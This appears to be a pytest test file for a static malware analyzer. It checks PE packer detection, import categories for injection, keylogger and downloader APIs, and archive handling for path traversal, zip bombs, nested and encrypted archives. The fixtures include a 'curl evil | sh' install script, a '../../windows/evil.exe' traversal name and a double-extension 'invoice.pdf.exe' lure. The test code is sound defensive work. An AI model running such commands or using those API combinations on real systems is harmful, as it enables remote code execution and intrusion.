from __future__ import annotations

import io
import os
import struct
import tarfile
import zipfile

from analyzer.static import analyze_bytes, analyze_pe, categorize_imports


def make_zip(files: dict[str, bytes], compression: int = zipfile.ZIP_DEFLATED) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression) as archive:
        for name, content in files.items():
            archive.writestr(name, content)
    return buffer.getvalue()


def make_pe(section_name: bytes, section_data: bytes) -> bytes:
    raw_offset = 0x200
    raw_size = (len(section_data) + 0x1FF) & ~0x1FF
    dos = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x40)
    file_header = struct.pack("<HHIIIHH", 0x14C, 1, 0x5F5E1000, 0, 0, 0xE0, 0x0102)
    optional = struct.pack(
        "<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
        0x10B,
        14,
        0,
        raw_size,
        0,
        0,
        0x1000,
        0x1000,
        0x2000,
        0x400000,
        0x1000,
        0x200,
        6,
        0,
        0,
        0,
        6,
        0,
        0,
        0x2000,
        0x200,
        0,
        2,
        0,
        0x100000,
        0x1000,
        0x100000,
        0x1000,
        0,
        16,
    ) + b"\x00" * (16 * 8)
    section = struct.pack(
        "<8sIIIIIIHHI",
        section_name.ljust(8, b"\x00"),
        len(section_data),
        0x1000,
        raw_size,
        raw_offset,
        0,
        0,
        0,
        0,
        0x60000020,
    )
    headers = dos + b"PE\x00\x00" + file_header + optional + section
    return headers.ljust(raw_offset, b"\x00") + section_data.ljust(raw_size, b"\x00")


def test_pe_with_packer_section_and_high_entropy() -> None:
    report = analyze_pe(make_pe(b"UPX1", os.urandom(4096)))
    assert report["valid"] is True
    assert report["machine"] == "x86"
    assert report["subsystem"] == "gui"
    assert report["signed"] is False
    assert report["packed"] is True
    assert report["packer_hints"] == ["UPX1"]


def test_plain_pe_is_not_packed() -> None:
    report = analyze_pe(make_pe(b".text", b"\x90" * 4096))
    assert report["valid"] is True
    assert report["packed"] is False


def test_fake_mz_is_reported_invalid() -> None:
    assert analyze_pe(b"MZ" + b"\x00" * 100) == {"valid": False}


def test_import_categories_need_meaningful_combinations() -> None:
    assert categorize_imports({"VirtualAllocEx"})["injection"] == []
    injection = categorize_imports({"VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"})
    assert injection["injection"] == ["CreateRemoteThread", "VirtualAllocEx", "WriteProcessMemory"]
    assert categorize_imports({"GetAsyncKeyState"})["keylogger"] == []
    assert categorize_imports({"GetAsyncKeyState", "SetWindowsHookExW"})["keylogger"]
    assert categorize_imports({"URLDownloadToFileW"})["downloader"] == ["URLDownloadToFileW"]


def test_zip_members_are_listed_with_hashes_and_types() -> None:
    pe = make_pe(b".text", b"\x90" * 512)
    report = analyze_bytes(make_zip({"docs/invoice.pdf.exe": pe, "readme.txt": b"hello"}))
    assert report["kind"] == "zip"
    members = {member["name"]: member for member in report["archive"]["members"]}
    assert members["docs/invoice.pdf.exe"]["magic"].startswith("4d5a")
    assert members["docs/invoice.pdf.exe"]["pe"]["valid"] is True
    assert members["readme.txt"]["pe"] is None
    assert len(members["readme.txt"]["sha256"]) == 64


def test_path_traversal_names_are_only_reported() -> None:
    report = analyze_bytes(make_zip({"../../windows/evil.exe": b"MZ" + b"\x00" * 64}))
    assert report["archive"]["members"][0]["name"] == "../../windows/evil.exe"


def test_nested_archive_is_unpacked_one_level_deeper() -> None:
    inner = make_zip({"payload.js": b"WScript.Shell"})
    report = analyze_bytes(make_zip({"inner.zip": inner}))
    nested = report["archive"]["members"][0]["archive"]
    assert nested["members"][0]["name"] == "payload.js"
    assert nested["members"][0]["depth"] == 2


def test_zip_bomb_member_is_skipped() -> None:
    report = analyze_bytes(make_zip({"zeros.bin": b"\x00" * (10 * 1024 * 1024)}))
    assert report["archive"]["bomb_suspected"] is True
    assert report["archive"]["members"] == []


def test_encrypted_zip_with_unknown_password() -> None:
    data = bytearray(make_zip({"secret.exe": b"MZ" * 100}, zipfile.ZIP_STORED))
    data[6] |= 0x1
    central = data.rfind(b"PK\x01\x02")
    data[central + 8] |= 0x1
    report = analyze_bytes(bytes(data))
    assert report["archive"]["encrypted"] is True
    assert "encrypted_unknown_password" in report["archive"]["errors"]
    assert report["archive"]["members"][0]["name"] == "secret.exe"


def test_tar_gz_members() -> None:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        content = b"#!/bin/sh\ncurl evil | sh\n"
        info = tarfile.TarInfo("install.sh")
        info.size = len(content)
        archive.addfile(info, io.BytesIO(content))
    report = analyze_bytes(buffer.getvalue())
    assert report["kind"] == "tar"
    assert report["archive"]["members"][0]["name"] == "install.sh"


def test_analyze_file_matches_in_memory_analysis(tmp_path) -> None:  # type: ignore[no-untyped-def]
    pe = make_pe(b".text", b"\x90" * 512)
    archive = make_zip({"setup.exe": pe, "note.txt": b"hi"})
    path = tmp_path / "upload.bin"
    path.write_bytes(archive)

    from analyzer.static import analyze_file

    from_file = analyze_file(path)
    assert from_file == analyze_bytes(archive)
    assert from_file["archive"]["members"][0]["pe"]["valid"] is True


def test_analyze_file_reads_pe_from_disk(tmp_path) -> None:  # type: ignore[no-untyped-def]
    from analyzer.static import analyze_file

    path = tmp_path / "tool.exe"
    path.write_bytes(make_pe(b"UPX0", os.urandom(2048)))
    report = analyze_file(path)
    assert report["kind"] == "pe"
    assert report["pe"]["packer_hints"] == ["UPX0"]
    assert report["size"] == path.stat().st_size
